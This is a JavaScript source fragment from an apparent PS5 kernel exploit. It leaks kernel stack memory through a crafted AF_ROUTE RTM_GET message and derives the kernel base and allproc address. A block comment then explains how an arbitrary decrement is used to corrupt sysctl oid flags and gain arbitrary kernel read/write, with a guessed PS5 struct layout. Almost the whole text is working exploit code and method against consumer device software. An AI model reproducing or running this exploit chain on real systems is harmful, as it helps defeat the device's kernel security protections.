// PS5 leak boundary (E9/T-904).
function leak_kaddrs() {
  logger.info('Leak kernel stack started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('LEAK', 'relapse leak start');
  }

  const leak_fd = make_socket(AF_ROUTE, SOCK_RAW);
  logger.debug(`leak_fd: ${leak_fd}`);

  const msg = rtmsg.new();

  msg.rtm.rtm_msglen = rt_msghdr.sizeof;
  msg.rtm.rtm_version = RTM_VERSION;
  msg.rtm.rtm_type = RTM_GET;
  msg.rtm.rtm_addrs = RTA_DST | RTA_AUTHOR;
  msg.rtm.rtm_seq = 0x1234;

  const dst_addr = sockaddr_in.new(msg.addr.add(msg.rtm.rtm_msglen));
  dst_addr.sin_len = DST_LEN;
  dst_addr.sin_family = AF_INET;
  dst_addr.sin_addr = 0x0100007f; // 127.0.0.1

  msg.rtm.rtm_msglen += DST_LEN;

  const author_addr = sockaddr_in.new(msg.addr.add(msg.rtm.rtm_msglen));
  author_addr.sin_len = AUTHOR_LEN;
  author_addr.sin_family = AF_INET6;

  msg.rtm.rtm_msglen += AUTHOR_LEN;

  const omsglen = msg.rtm.rtm_msglen;

  if (fn.write.invoke(leak_fd, msg.addr, msg.rtm.rtm_msglen).eq(-1)) {
    throw new SyscallError(`Unable to write to fd ${leak_fd} !!`);
  }

  if (fn.read.invoke(leak_fd, msg.addr, msg.rtm.rtm_msglen).eq(-1)) {
    throw new SyscallError(`Unable to read from fd ${leak_fd} !!`);
  }

  if (fn.close.invoke(leak_fd) === -1) {
    throw new SyscallError(`Unable to close fd ${fd} !!`);
  }

  if (msg.rtm.rtm_msglen === omsglen) {
    mem.free(msg.addr);
    throw new Error('Unable to leak kernel stack !!');
  }

  const offset = msg.rtm.rtm_msglen - rt_msghdr.sizeof - DST_LEN;
  const size = msg.rtm.rtm_msglen - offset;

  const stack = new ArrayBuffer(size);
  const view = new DataView(stack);

  mem.copy(stack.data(), msg.addr.add(offset), size);
  mem.free(msg.addr);

  logger.info('Leaked kernel stack !!');

  const rtmsg2_ret = view.getBInt(0xa8, true);
  logger.debug(`rtmsg2_ret: ${rtmsg2_ret}`);

  kernel_base = rtmsg2_ret.sub(impl.k_route_output_rtmsg2_ret);
  logger.info(`kernel base: ${kernel_base}`);

  allproc = kernel_base.add(impl.k_allproc);
  logger.debug(`allproc: ${allproc}`);

  if (typeof diag !== 'undefined') {
    diag.validate_kernel_base('kernel_base', kernel_base);
    diag.validate_pointer('allproc', allproc);
    diag.checkpoint('LEAK', 'relapse leak done');
  }
}

/*
We use leaked kernel base/addresses and arbitrary decrement to corrupt static sysctl oids that has sysctl_handle_int and oid_arg1
by corrupting oid_kind BYTE3 so that it has CTLFLAG_WR and CTLFLAG_ANYBODY which allows sysctl write and oid_enabled to allow it
to be used in userland, this is so that master oid can control oid_arg1 of victim oid and achieve kernel read/write by using sysctl 
syscall as shown below: 

int
sysctl_handle_int(SYSCTL_HANDLER_ARGS)
{
	int tmpout, error = 0;

	if (arg1)
		tmpout = *(int *)arg1;
	else
		tmpout = arg2;
	error = SYSCTL_OUT(req, &tmpout, sizeof(int));

	if (error || !req->newptr)
		return (error);

	if (!arg1)
		error = EPERM;
	else
		error = SYSCTL_IN(req, arg1, sizeof(int));
	return (error);
}

this will only allow for restricted kernel read/write into kernel .data since single master can only control lower 4 bytes of oid_arg1
then we can use existing master/victim to corrupt another sysctl oid as 2nd master that controlles upper part of oid_arg1 which allows
us to achieve arbitrary kernel read/write

ps5 struct:

struct sysctl_oid {                           // sizeof(sysctl_oid) == 0x60
	struct sysctl_oid_list oid_children;        // 0x00
	struct sysctl_oid_list *oid_parent;         // 0x08
	SLIST_ENTRY(sysctl_oid) oid_link;           // 0x10
	int		 oid_number;                          // 0x18
	u_int		 oid_kind;                          // 0x1C
	void		*oid_arg1;                          // 0x20
	intmax_t	 oid_arg2;                        // 0x28
	const char	*oid_name;                      // 0x30
	int		(*oid_handler)(SYSCTL_HANDLER_ARGS);  // 0x38
	const char	*oid_fmt;                       // 0x40
	int		 oid_refcnt;                          // 0x48
	u_int		 oid_running;                       // 0x4C
	const char	*oid_descr;                     // 0x50
  int		 oid_enabled; (guessed)               // 0x58
	int		 oid_called; (guessed)                // 0x5C
};
*/
